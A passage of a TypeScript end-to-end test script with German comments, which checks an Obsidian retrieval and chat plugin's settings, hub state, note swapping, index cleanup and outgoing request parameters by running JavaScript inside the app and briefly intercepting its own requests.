          const sec = [...document.querySelectorAll(".okit-collapsible")].find(s => (s.querySelector(".okit-collapsible-header")?.textContent || "").includes(${JSON.stringify(title)}));
          if (!sec) return { found: false, open: false, text: "", modes: 0 };
          return { found: true, open: !sec.classList.contains("is-collapsed"), text: sec.textContent || "", modes: sec.querySelectorAll(".setting-item-heading").length };
        `);
        await st.send("Page.bringToFront");
        await st.evaluate(`
          const sec = [...document.querySelectorAll(".okit-collapsible")].find(s => (s.querySelector(".okit-collapsible-header")?.textContent || "").includes(${JSON.stringify(title)}));
          if (sec && sec.classList.contains("is-collapsed")) sec.querySelector(".okit-collapsible-header").click();
          await new Promise(r => setTimeout(r, 500));
          return true;
        `);
        const n1 = await readSection();
        const headPrefix = KR.head("\u0001", "", "", "").split("\u0001")[0] ?? "";
        const modeNames = (["grounded", "structured", "transform"] as const).map((m) => KR.modeHeading(m));
        // Seit Kit 0.76.0 folgt die Zeile „Stufenwahl im Chat“ allein der Option `levelPicker` des Plugins; vault-rag setzt sie nicht (die Modellzeile zeigt die Stufen immer als Dropdown), die Zeile darf nicht erscheinen.
        const stufenwahlZeile = /Level picker in chat|Stufenwahl im Chat/.test(n1.text);
        record(W7I.n1, n1.found && n1.open && n1.text.includes(headPrefix) && modeNames.every((m) => n1.text.includes(m)) && !stufenwahlZeile,
          `gefunden: ${n1.found} · offen: ${n1.open} · Kopfzeile: ${n1.text.includes(headPrefix)} · Modi: ${modeNames.filter((m) => n1.text.includes(m)).join(", ")} · Zeile „Stufenwahl im Chat“: ${stufenwahlZeile ? "ERSCHEINT" : "nicht vorhanden"}`);

        // N2: Temperatur im ERSTEN Modus (grounded) setzen, dann zuruecksetzen.
        const setOverride = await st.evaluate<boolean>(`
          const sec = [...document.querySelectorAll(".okit-collapsible")].find(s => (s.querySelector(".okit-collapsible-header")?.textContent || "").includes(${JSON.stringify(title)}));
          const input = sec?.querySelector('input[data-field="temperature"]');
          if (!input || input.disabled) return false;
          input.value = "0.9";
          input.dispatchEvent(new Event("blur"));
          await new Promise(r => setTimeout(r, 900));
          return true;
        `);
        const afterSet = await main.evaluate<{ overrides: unknown; family: string | null }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return { overrides: p.settings.request.overrides.grounded ?? null, family: p.llm.source().family };
        `);
        const n2a = await readSection();
        const gesetzt = JSON.stringify(afterSet.overrides).includes('"temperature":0.9');
        await st.evaluate(`
          const sec = [...document.querySelectorAll(".okit-collapsible")].find(s => (s.querySelector(".okit-collapsible-header")?.textContent || "").includes(${JSON.stringify(title)}));
          const row = sec?.querySelector('input[data-field="temperature"]')?.closest(".setting-item");
          const btn = row?.querySelector(".extra-setting-button, .clickable-icon");
          if (btn) btn.click();
          await new Promise(r => setTimeout(r, 900));
          return !!btn;
        `);
        const afterReset = await main.evaluate<unknown>(`
          return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.request.overrides.grounded ?? null;
        `);
        const n2b = await readSection();
        record(W7I.n2, setOverride && gesetzt && n2a.open && afterReset === null && n2b.open,
          `gesetzt: ${gesetzt} (Familie ${String(afterSet.family)}) · nach dem Setzen offen: ${n2a.open} · nach dem Zurücksetzen gelöscht: ${afterReset === null} · offen: ${n2b.open}`);
      } catch (e) {
        unmeasured(W7I.n1, `Einstellungen nicht erreichbar: ${String(e)} — nichts gemessen`);
        unmeasured(W7I.n2, `Einstellungen nicht erreichbar: ${String(e)} — nichts gemessen`);
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const r = structuredClone(p.settings.request); delete r.overrides.grounded; p.settings.request = r;
          await p.saveSettings(); return true;
        `).catch(() => console.log("  ! Anfrage-Überschreibung konnte nicht zurückgesetzt werden"));
        await schliesseEinstellungen(main);
        st?.close();
      }

      // N3 + N4: Chat-Knopf und Stufenwahl.
      const chatDom = `
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));`;
      try {
        const saved = await main.evaluate<unknown>(`return structuredClone(app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.request);`);
        // Seit Kit 0.73.0 ist die Denk-Steuerung in der Modellzeile immer ein Dropdown mit dem Symbol davor (brain bei aus, brain-cog sonst); der Zustands-Knopf gibt es dort nicht mehr.
        const readWahl = `
          const sel = document.querySelector(".vault-rag-chat .okit-thinking-control select");
          const ico = document.querySelector(".vault-rag-chat .okit-thinking-icon svg");
          const pl = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return sel ? { value: sel.value, cog: !!ico && String(ico.getAttribute("class")).includes("brain-cog"), stored: pl.settings.request.thinking.grounded ?? null } : null;`;
        const waehle = (v: string): string => `
          const sel = document.querySelector(".vault-rag-chat .okit-thinking-control select");
          if (sel) { sel.value = ${JSON.stringify(v)}; sel.dispatchEvent(new Event("change")); }
          await new Promise(r => setTimeout(r, 600)); return true;`;
        type Wahl = { value: string; cog: boolean; stored: string | null } | null;
        await main.evaluate<unknown>(`${chatDom} return true;`);
        await main.evaluate(waehle("off"));
        const v0 = await main.evaluate<Wahl>(readWahl);
        await main.evaluate(waehle("low"));
        const v1 = await main.evaluate<Wahl>(readWahl);
        const umgeschaltet = !!v0 && !!v1 && v0.value === "off" && v0.stored === "off" && !v0.cog && v1.value === "low" && v1.stored === "low" && v1.cog;
        record(W7I.n3, umgeschaltet,
          `aus: Wert ${v0?.value} · gespeichert ${String(v0?.stored)} · Symbol brain-cog ${v0?.cog} → an: Wert ${v1?.value} · gespeichert ${String(v1?.stored)} · Symbol brain-cog ${v1?.cog}`);

        // N4: Dropdown wählen, der Zustands-Knopf ist nicht mehr da.
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.openHub("related"); await new Promise(r => setTimeout(r, 300));
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          return true;`);
        const n4 = await main.evaluate<{ hasSelect: boolean; buttonGone: boolean; stored: string | null }>(`
          const sel = document.querySelector(".vault-rag-chat .okit-thinking-control select");
          if (sel) { sel.value = "high"; sel.dispatchEvent(new Event("change")); }
          await new Promise(r => setTimeout(r, 600));
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return { hasSelect: !!sel, buttonGone: !document.querySelector(".vault-rag-chat .okit-thinking-toggle"), stored: p.settings.request.thinking.grounded ?? null };`);
        record(W7I.n4, n4.hasSelect && n4.buttonGone && n4.stored === "high",
          `Dropdown: ${n4.hasSelect} · Knopf weg: ${n4.buttonGone} · gespeichert: ${String(n4.stored)}`);
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.saveRequestSettings(${JSON.stringify(saved)}); return true;`);
      } catch (e) {
        unmeasured(W7I.n3, `Chat-Panel nicht erreichbar: ${String(e)} — nichts gemessen`);
        unmeasured(W7I.n4, `Chat-Panel nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Hub-Ort (Welle 30): ohne offenen Hub öffnet openHub am Desktop in der rechten Seitenleiste; ein zweiter Aufruf legt keinen zweiten an.
      try {
        const ort = await main.evaluate<{ vorher: number; n1: number; seite1: boolean; n2: number; mobil: boolean }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; const ws = app.workspace;
          ws.detachLeavesOfType("vault-retrieval-hub"); await new Promise(r => setTimeout(r, 300));
          const vorher = ws.getLeavesOfType("vault-retrieval-hub").length;
          await p.openHub("related"); await new Promise(r => setTimeout(r, 500));
          const l1 = ws.getLeavesOfType("vault-retrieval-hub");
          const seite1 = l1.length === 1 && l1[0].getRoot() === ws.rightSplit;
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 500));
          return { vorher, n1: l1.length, seite1, n2: ws.getLeavesOfType("vault-retrieval-hub").length, mobil: document.body.classList.contains("is-mobile") };`);
        record(HUB_ORT_PUNKT, !ort.mobil && ort.vorher === 0 && ort.n1 === 1 && ort.seite1 && ort.n2 === 1,
          `Desktop (is-mobile ${ort.mobil}) · vorher ${ort.vorher} Hubs · danach ${ort.n1} · in der rechten Seitenleiste: ${ort.seite1} · nach dem zweiten Öffnen ${ort.n2}`);
      } catch (e) {
        unmeasured(HUB_ORT_PUNKT, `Hub nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Hub-Zustand (Welle 33): Verlauf ins Chat-Panel legen, Blatt schließen, Hub neu öffnen. Gegenprobe im selben Punkt: ein zweites Blatt bei offenem ersten
      // bekommt eigene Panels und zeigt die Marke NICHT; nur so ist „steht im neuen Blatt“ mehr als ein Treffer im Textinhalt irgendeines Blatts.
      try {
        const z = await main.evaluate<{ markeVorher: boolean; zweitesGleich: boolean; zweitesMarke: boolean; gleich: boolean; markeDa: boolean; anzahl: number }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; const ws = app.workspace; const TYP = "vault-retrieval-hub";
          const MARKE = "hubzustand-marke-" + Date.now(); const warte = (ms) => new Promise(r => setTimeout(r, ms));
          const chatPanel = (leaf) => leaf.view.panelById("chat");
          ws.detachLeavesOfType(TYP); await warte(300);
          await p.openHub("chat"); await warte(500);
          const a = ws.getLeavesOfType(TYP)[0]; const panelA = chatPanel(a);
          const markeVorher = a.view.contentEl.textContent.includes(MARKE);
          panelA.history = { entries: [{ kind: "user", id: 1, text: MARKE }], nextId: 2 };
          // Gegenprobe: zweites Blatt bei offenem ersten
          const b = ws.getRightLeaf(true); await b.setViewState({ type: TYP, active: false }); await warte(500);
          const panelB = chatPanel(b); const zweitesGleich = panelB === panelA; const zweitesMarke = b.view.contentEl.textContent.includes(MARKE);
          // Das Blatt, das zuletzt schließt, legt seine Panels zurück: erst das zweite, dann das erste (mit detachLeavesOfType zugleich entschiede die Reihenfolge des Obsidian-Aufrufs).
          b.detach(); await warte(300); a.detach(); await warte(300);
          await p.openHub("chat"); await warte(500);
          const c = ws.getLeavesOfType(TYP)[0];
          const gleich = chatPanel(c) === panelA; const markeDa = c.view.contentEl.textContent.includes(MARKE);
          // Aufräumen: leerer Verlauf, frisches Blatt (spätere Punkte erwarten einen leeren Chat)
          panelA.history = { entries: [], nextId: 1 };
          ws.detachLeavesOfType(TYP); await warte(300);
          await p.openHub("chat"); await warte(500);
          return { markeVorher, zweitesGleich, zweitesMarke, gleich, markeDa, anzahl: ws.getLeavesOfType(TYP).length };`);
        record(HUB_ZUSTAND_PUNKT, !z.markeVorher && !z.zweitesGleich && !z.zweitesMarke && z.gleich && z.markeDa && z.anzahl === 1,
          `Marke vor dem Füllen im Blatt: ${z.markeVorher} · zweites Blatt bei offenem ersten: gleiche Panels ${z.zweitesGleich}, Marke ${z.zweitesMarke} · nach Schließen und Öffnen: gleiche Panels ${z.gleich}, Marke im neuen Blatt ${z.markeDa} · Hubs danach ${z.anzahl}`);
      } catch (e) {
        unmeasured(HUB_ZUSTAND_PUNKT, `Hub nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Such-Zustand (Welle 34): Text ins Suchfeld, Ergebnis abwarten, Blatt schließen, Hub neu öffnen. Gegenprobe im selben Punkt: ein zweites Blatt bei offenem ersten
      // hat eigene Panels und ein leeres Feld; nur so ist „steht im neuen Blatt“ mehr als ein Rest im Feld irgendeines Blatts.
      try {
        const s = await main.evaluate<{ vorher: string; zweitesFeld: string; vorherErgebnis: string; feldDa: string; ergebnisDa: string; gleich: boolean; anzahl: number }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; const ws = app.workspace; const TYP = "vault-retrieval-hub";
          const MARKE = "suchzustand marke " + Date.now(); const warte = (ms) => new Promise(r => setTimeout(r, ms));
          const feld = (leaf) => leaf.view.contentEl.querySelector(".vault-rag-search-input");
          const erg = (leaf) => (leaf.view.contentEl.querySelector(".vault-rag-search-results")?.textContent ?? "");
          ws.detachLeavesOfType(TYP); await warte(300);
          await p.openHub("search"); await warte(500);
          const a = ws.getLeavesOfType(TYP)[0]; const panelA = a.view.panelById("search");
          const vorher = feld(a).value;
          feld(a).value = MARKE; feld(a).dispatchEvent(new Event("input", { bubbles: true }));
          { const t0 = Date.now(); while (!panelA.lastResult && Date.now() - t0 < 15000) await warte(200); }
          const vorherErgebnis = erg(a);
          const b = ws.getRightLeaf(true); await b.setViewState({ type: TYP, active: false }); await warte(500);
          const zweitesFeld = feld(b).value;
          b.detach(); await warte(300); a.detach(); await warte(300);
          await p.openHub("search"); await warte(700);
          const c = ws.getLeavesOfType(TYP)[0];
          const feldDa = feld(c).value; const ergebnisDa = erg(c); const gleich = c.view.panelById("search") === panelA;
          // Aufräumen: Zustand leeren, frisches Blatt (spätere Punkte erwarten einen leeren Hub)
          panelA.lastQuery = ""; panelA.lastResult = null;
          ws.detachLeavesOfType(TYP); await warte(300);
          await p.openHub("chat"); await warte(500);
          return { vorher, zweitesFeld, vorherErgebnis, feldDa, ergebnisDa, gleich, anzahl: ws.getLeavesOfType(TYP).length, marke: MARKE };`);
        record(SUCH_ZUSTAND_PUNKT, s.vorher === "" && s.zweitesFeld === "" && s.feldDa.startsWith("suchzustand marke ") && s.vorherErgebnis !== "" && s.ergebnisDa === s.vorherErgebnis && s.gleich && s.anzahl === 1,
          `Feld vor dem Tippen „${s.vorher}“ · zweites Blatt bei offenem ersten: Feld „${s.zweitesFeld}“ · nach Schließen und Öffnen: gleiche Panels ${s.gleich}, Feld „${s.feldDa}“, Ergebnis „${s.ergebnisDa.slice(0, 60)}“ gleich dem vor dem Schließen „${s.vorherErgebnis.slice(0, 60)}“ · Hubs danach ${s.anzahl}`);
      } catch (e) {
        unmeasured(SUCH_ZUSTAND_PUNKT, `Hub nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Smart-Apply-Tausch (Welle 34): `swapNoteText` gegen die laufende Instanz, an einer Fixture-Notiz, die kein anderer Punkt braucht; am Ende steht der Ausgangstext wieder da.
      // Gültigkeit (CORE-TEST-22): „ungespeichert“ gilt nur, wenn die Platte das Tippen zum Zeitpunkt des Tauschs noch nicht trägt (Obsidian speichert nach rund 2 s) — alles in einem Zug, ohne Warten dazwischen.
      try {
        const x = await main.evaluate<Record<string, unknown>>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; const ws = app.workspace; const ad = app.vault.adapter;
          const warte = (ms) => new Promise(r => setTimeout(r, ms));
          const PFAD = "Notes/Writing habits.md";
          const offen = () => ws.getLeavesOfType("markdown").find(l => l.view.file && l.view.file.path === PFAD);
          const orig = await ad.read(PFAD);
          const out = { zuAnfang: !offen() };
          out.falsch = await p.swapNoteText(PFAD, orig + "x", orig + "\\nFALSCH");
          out.nachFalsch = (await ad.read(PFAD)) === orig;
          out.ok1 = await p.swapNoteText(PFAD, orig, orig + "\\nTAUSCH-1");
          out.platte1 = (await ad.read(PFAD)) === orig + "\\nTAUSCH-1";
          await ws.openLinkText(PFAD, "", false); await warte(800);
          const leaf = offen(); const view = leaf.view;
          if (view.getMode() !== "source") { await view.setState({ ...view.getState(), mode: "source" }, { history: false }); await warte(300); }
          out.modus = view.getMode();
          const ed = view.editor; const letzte = ed.lastLine();
          ed.replaceRange(" GETIPPT", { line: letzte, ch: ed.getLine(letzte).length });
          const platteVorher = await ad.read(PFAD);
          out.ungespeichert = !platteVorher.includes("GETIPPT");
          out.stale = await p.swapNoteText(PFAD, platteVorher, platteVorher + "\\nTAUSCH-2");
          out.tippenBleibt = ed.getValue().includes("GETIPPT") && !ed.getValue().includes("TAUSCH-2");
          const edText = ed.getValue();
          out.ok2 = await p.swapNoteText(PFAD, edText, edText + "\\nTAUSCH-3");
          out.imEditor = ed.getValue().endsWith("TAUSCH-3");
          out.aufPlatte = (await ad.read(PFAD)).endsWith("TAUSCH-3");
          leaf.detach(); await warte(300);
          const jetzt = await ad.read(PFAD);
          await p.swapNoteText(PFAD, jetzt, orig);
          out.zurueck = (await ad.read(PFAD)) === orig;
          return out;`);
        const gut = x.zuAnfang === true && x.falsch === false && x.nachFalsch === true && x.ok1 === true && x.platte1 === true && x.modus === "source"
          && x.stale === false && x.tippenBleibt === true && x.ok2 === true && x.imEditor === true && x.aufPlatte === true && x.zurueck === true;
        if (x.ungespeichert !== true) unmeasured(TAUSCH_PUNKT, `die Platte trug das Tippen schon beim Tausch (${JSON.stringify(x)}): der ungespeicherte Fall ist nicht hergestellt`);
        else record(TAUSCH_PUNKT, gut, `Notiz zu: falscher Stand false ${String(x.falsch)}, richtiger true ${String(x.ok1)}, Platte ${String(x.platte1)} · Editor (${String(x.modus)}) mit ungespeichertem Tippen: Tausch gegen Plattenstand ${String(x.stale)} (Soll false), Tippen bleibt ${String(x.tippenBleibt)} · gegen den Editorstand ${String(x.ok2)}, im Editor ${String(x.imEditor)}, auf der Platte sofort ${String(x.aufPlatte)} · Ausgangstext zurück ${String(x.zurueck)}`);
      } catch (e) {
        unmeasured(TAUSCH_PUNKT, `Tausch nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Neu säen (Welle 33): echte Auflösung zweimal, Indexer-Identität vorher/nachher; Gegenprobe mit einem erfundenen Modell, danach echte Auflösung zur Wiederherstellung.
      try {
        const n = await main.evaluate<{ gleich1: boolean; gleich2: boolean; gegen: boolean; zurueck: boolean }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const li0 = p.liveIndexer;
          await p.resolveAndReconnectEmbedder(); const gleich1 = p.liveIndexer === li0;
          await p.resolveAndReconnectEmbedder(); const gleich2 = p.liveIndexer === li0;
          const echt = p.embeddingModelInUse;
          p.applyEmbeddingResolution({ state: "active", skipped: [], source: { kind: "local", config: { url: "http://127.0.0.1:1" }, model: "gegenprobe-modell", sentModel: "gegenprobe-modell" } });
          const gegen = p.liveIndexer !== li0 && p.embeddingModelInUse === "gegenprobe-modell";
          await p.resolveAndReconnectEmbedder();
          return { gleich1, gleich2, gegen, zurueck: p.embeddingModelInUse === echt };`);
        record(NEU_SAEEN_PUNKT, n.gleich1 && n.gleich2 && n.gegen && n.zurueck,
          `erste Auflösung: Indexer gleich ${n.gleich1} · zweite: ${n.gleich2} · Gegenprobe (anderes Modell): ersetzt ${n.gegen} · danach wieder das echte Modell: ${n.zurueck}`);
      } catch (e) {
        unmeasured(NEU_SAEEN_PUNKT, `Plugin nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Tote Zeilen (Welle 33): zwei erfundene Zeilen ohne Datei in den Index legen (A: Frist abgelaufen, B: gerade erst beobachtet), fegen, von der Platte neu laden (Wahrheit ist index.bin).
      try {
        const z = await main.evaluate<{ real: number; r1Entfernt: number; r1Wartet: number; vorA: boolean; r2Entfernt: number; r2Wartet: number; nachA: boolean; nachB: boolean; echteDanach: number; r3Entfernt: number; nachB3: boolean; echteEnde: number }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; const li = p.liveIndexer;
          const key = "vault-rag.dead-rows:" + app.vault.getName(); const A = "geisterzeile-w33-a.md", B = "geisterzeile-w33-b.md";
          const proto = [...li.noteVectors.values()][0]; const real = p.index.paths.length; const TAG = 25 * 3600 * 1000;
          const add = async (n) => { li.noteVectors.set(n, proto.slice()); await li.persist("live"); p.index = li.buildIndex(); };
          const vonPlatte = async () => { await p.loadIndex(); return p.index.paths; };
          try {
            localStorage.removeItem(key);
            await add(A);
            const r1 = await p.sweepDeadRows(); const vorA = (await vonPlatte()).includes(A);
            localStorage.setItem(key, JSON.stringify({ [A]: Date.now() - TAG }));
            await add(B);
            const r2 = await p.sweepDeadRows(); const nach = await vonPlatte();
            const nachA = nach.includes(A), nachB = nach.includes(B), echteDanach = nach.filter((x) => !x.startsWith("geisterzeile-w33")).length;
            // Die Sicherung nach dem ersten Fegen läuft im Hintergrund über dieselbe Kette; solange sie läuft, fegt sich nichts (indexOpsRunning > 0): abwarten.
            for (let i = 0; i < 100 && p.indexOpsRunning > 0; i++) await new Promise((r) => setTimeout(r, 100));
            localStorage.setItem(key, JSON.stringify({ [B]: Date.now() - TAG }));
            const r3 = await p.sweepDeadRows(); const ende = await vonPlatte();
            return { real, r1Entfernt: r1.removed, r1Wartet: r1.waiting, vorA, r2Entfernt: r2.removed, r2Wartet: r2.waiting, nachA, nachB, echteDanach, r3Entfernt: r3.removed, nachB3: ende.includes(B), echteEnde: ende.filter((x) => !x.startsWith("geisterzeile-w33")).length };
          } finally { localStorage.removeItem(key); }`);
        record(TOTE_ZEILEN_PUNKT,
          z.r1Entfernt === 0 && z.r1Wartet === 1 && z.vorA && z.r2Entfernt === 1 && z.r2Wartet === 1 && !z.nachA && z.nachB && z.echteDanach === z.real && z.r3Entfernt === 1 && !z.nachB3 && z.echteEnde === z.real,
          `erste Beobachtung: entfernt ${z.r1Entfernt}, wartet ${z.r1Wartet}, Zeile A auf der Platte ${z.vorA} · nach der Frist für A: entfernt ${z.r2Entfernt}, wartet ${z.r2Wartet}, A noch da ${z.nachA}, B (frisch) noch da ${z.nachB} · echte Zeilen ${z.real} → ${z.echteDanach} · B nach seiner Frist: entfernt ${z.r3Entfernt}, noch da ${z.nachB3}, echte Zeilen am Ende ${z.echteEnde}`);
      } catch (e) {
        unmeasured(TOTE_ZEILEN_PUNKT, `Plugin nicht erreichbar: ${String(e)} — nichts gemessen`);
      }

      // Gesendeter Body. Haken auf XMLHttpRequest.prototype.send: die Anfrage wird gelesen und
      // abgebrochen. `window.__w14Bodies` haelt die Bodies; im finally wird der Haken entfernt.
      try {
        await main.evaluate(`
          window.__w14Bodies = [];
          window.__w14Send = XMLHttpRequest.prototype.send;
          XMLHttpRequest.prototype.send = function (body) {
            try {
              const j = JSON.parse(String(body));
              if (j && Array.isArray(j.messages)) { window.__w14Bodies.push(j); this.abort(); return; }
            } catch {}
            return window.__w14Send.apply(this, arguments);
          };
          // Seit dem Kit-Transport über fetch (Welle 50) streamt der Chat ohne XHR; beide Wege werden abgegriffen.
          window.__w14Fetch = window.fetch;
          window.fetch = function (url, init) {
            try {
              const j = JSON.parse(String(init?.body));
              if (j && Array.isArray(j.messages)) { window.__w14Bodies.push(j); return Promise.resolve(new Response("data: [DONE]\\n\\n", { status: 200, headers: { "content-type": "text/event-stream" } })); }
            } catch {}
            return window.__w14Fetch.apply(this, arguments);
          };
          return true;`);
        // Chat ueber die Oberflaeche.
        await main.evaluate(`
          ${chatDom}
          const ta = document.querySelector(".okit-chat-input");
          await ${NEU_JS}();
          ta.value = "Antworte mit einem Wort.";
          ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        await pollUntil(main, `return window.__w14Bodies.length >= 1;`, 20_000, 250).catch(() => false);
        const chatBody = await main.evaluate<Record<string, unknown> | null>(`return window.__w14Bodies[0] ?? null;`);
        record(W7I.chat, chatBody !== null && chatBody.temperature === 0.4,
          chatBody ? `temperature=${String(chatBody.temperature)} · Felder: ${Object.keys(chatBody).filter((k) => k !== "messages" && k !== "stream").join(", ")}` : "kein Body abgegriffen");
        await main.evaluate(`await ${NEU_JS}(); return true;`);

        // Umformatieren ueber den Panel-Knopf (wie 7g), Probe-Notiz im eigenen Tab.
        const before = await main.evaluate<number>(`return window.__w14Bodies.length;`);
        const started = await main.evaluate<boolean>(`
          let f = app.vault.getAbstractFileByPath("w14-body-probe.md");
          if (!f) f = await app.vault.create("w14-body-probe.md", "Ein kurzer Satz zum Umformen.\\n");
          const leaf = app.workspace.getLeaf("tab"); window.__w14Leaf = leaf;
          await leaf.openFile(f, { state: { mode: "source" } });
          app.workspace.setActiveLeaf(leaf, { focus: true });
          await new Promise(r => setTimeout(r, 600));
          const ed = app.workspace.activeEditor?.editor; if (!ed) return false;
          ed.setSelection({ line: 0, ch: 0 }, { line: 0, ch: ed.getLine(0).length });
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.captureSelection(); p.reformatPanel?.refresh();
          app.commands.executeCommandById("vault-retrieval:open-reformat");
          await new Promise(r => setTimeout(r, 800));
          const nodes = [...document.querySelectorAll(".vault-rag-reformat-group-title, .vault-rag-reformat-btn")];
          let titles = 0; const llm = [];
          for (const n of nodes) {
            if (n.classList.contains("vault-rag-reformat-group-title")) { titles++; continue; }
            if (titles === 2 && !n.closest(".vault-rag-reformat-freetext")) llm.push(n);
          }
          const usable = llm.filter(b => !b.disabled);
          if (!usable.length) return false;
          usable[0].click();
          return true;`);
        if (!started) unmeasured(W7I.reformat, "Probe-Notiz/Auswahl nicht herstellbar — nichts gemessen");
        else {
          await pollUntil(main, `return window.__w14Bodies.length > ${before};`, 20_000, 250).catch(() => false);
          const rb = await main.evaluate<Record<string, unknown> | null>(`return window.__w14Bodies[${before}] ?? null;`);
          record(W7I.reformat, rb !== null && rb.temperature === 0.2 && typeof rb.max_tokens === "number" && (rb.max_tokens as number) >= 4096,
            rb ? `temperature=${String(rb.temperature)} · max_tokens=${String(rb.max_tokens)}` : "kein Body abgegriffen");
        }
        // Smart Apply: im Fixture aus — kurz einschalten (Plugin neu laden, das Panel entsteht beim
        // Laden), einen Lauf anstossen, den Body greifen, alles zurueckstellen. Gelingt der Aufbau
        // nicht, ist der Punkt „nichts gemessen“ (kein Skip ohne Grund).
        const smartBefore = await main.evaluate<number>(`return window.__w14Bodies.length;`);
        let smartBody: Record<string, unknown> | null = null;
        let smartWhy = "";
        try {
          await main.evaluate(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            window.__w14SmartWas = !!p.settings.smartApplyEnabled;
            p.settings.smartApplyEnabled = true; await p.saveSettings();
            await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
            await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
            return true;`);
          await pollUntil(main, `return !!app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
          const ok = await main.evaluate<boolean>(`
            const f = app.vault.getMarkdownFiles().find(x => x.path.startsWith("Notes/") && x.stat.size > 200 && !x.path.startsWith("Notes/Integrator"));
            if (!f) return false;
            const leaf = app.workspace.getLeaf("tab"); window.__w14Leaf2 = leaf;
            await leaf.openFile(f, { state: { mode: "source" } });
            app.workspace.setActiveLeaf(leaf, { focus: true });
            await new Promise(r => setTimeout(r, 800));
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            await p.openHub("smart-apply");
            await new Promise(r => setTimeout(r, 2500));
            const run = document.querySelector(".vault-rag-sa-run");
            if (!run || run.disabled || run.classList.contains("is-disabled")) return false;
            run.click();
            return true;`);
          if (!ok) smartWhy = "Lauf-Knopf nicht bedienbar (keine Vorlage/Notiz im Fixture?)";
          else {
            await pollUntil(main, `return window.__w14Bodies.length > ${smartBefore};`, 25_000, 250).catch(() => false);
            smartBody = await main.evaluate<Record<string, unknown> | null>(`return window.__w14Bodies[${smartBefore}] ?? null;`);
            if (!smartBody) smartWhy = "kein Body in 25 s abgegriffen";
          }
        } catch (e) {
          smartWhy = String(e);
        } finally {
          await main.evaluate(`
            document.querySelector(".vault-rag-sa-stop")?.click();
            try { window.__w14Leaf2?.detach(); } catch {} delete window.__w14Leaf2;
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            p.settings.smartApplyEnabled = !!window.__w14SmartWas; delete window.__w14SmartWas;
            await p.saveSettings();
            await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
            await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
            return true;`).catch(() => console.log("  ! Smart Apply konnte nicht zurückgestellt werden"));
          await pollUntil(main, `return !!app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
        }
        if (smartBody) {
          record(W7I.smart, smartBody.temperature === 0.1 && typeof smartBody.max_tokens === "number" && (smartBody.max_tokens as number) >= 4096,
            `temperature=${String(smartBody.temperature)} · max_tokens=${String(smartBody.max_tokens)}`);
        } else {
          unmeasured(W7I.smart, `${smartWhy} — nichts gemessen`);
        }
      } finally {
        await main.evaluate(`
          if (window.__w14Send) XMLHttpRequest.prototype.send = window.__w14Send;
          if (window.__w14Fetch) window.fetch = window.__w14Fetch;
          delete window.__w14Fetch; delete window.__w14Send; delete window.__w14Bodies;
          const m = document.querySelector(".vault-rag-reformat-result")?.closest(".modal");
          const d = m && [...m.querySelectorAll("button")].find(b => /verwerf|discard/i.test(b.textContent || ""));
          if (d) d.click();
          try { window.__w14Leaf?.detach(); } catch {} delete window.__w14Leaf;
          const f = app.vault.getAbstractFileByPath("w14-body-probe.md");
          if (f) await app.vault.delete(f);
          return true;`).catch(() => console.log("  ! Body-Haken oder Probe-Notiz konnten nicht zurückgesetzt werden"));
      }
    }

    // --- 7j. Stream-Bereiche (Welle 20): Folge-Regel und Denkblock im Strom ---------------------
    // Gegen den zentralen Stub der Stub-Lage: tokengroße Stücke (8 Zeichen) im kurzen Takt, der Strom hält danach offen
    // (`nachlaufMs`), damit die Messung nie am Schluss-Draw liegt. Smart Apply streamt mit Reasoning in einen Bereich mit
    // eigener Höhe (220 px, scrollt selbst); das Umformulieren-Modal hat kein Reasoning und scrollt über `contentEl`.
    {
      const N = STREAM_PUNKTE;
      if (!stubLage) {
        for (const n of Object.values(N)) unmeasured(n, "Stub-Lage nicht hergestellt — nichts gemessen");
      } else {
        const stub = stubLage;
        const zeilen = (k: number): string => Array.from({ length: k }, (_, i) => `Zeile ${String(i + 1).padStart(3, "0")}: abcdefghij klmnopqrs\n`).join("");
        // Absatzgroße Stücke: fünf Zeilen je Stück.
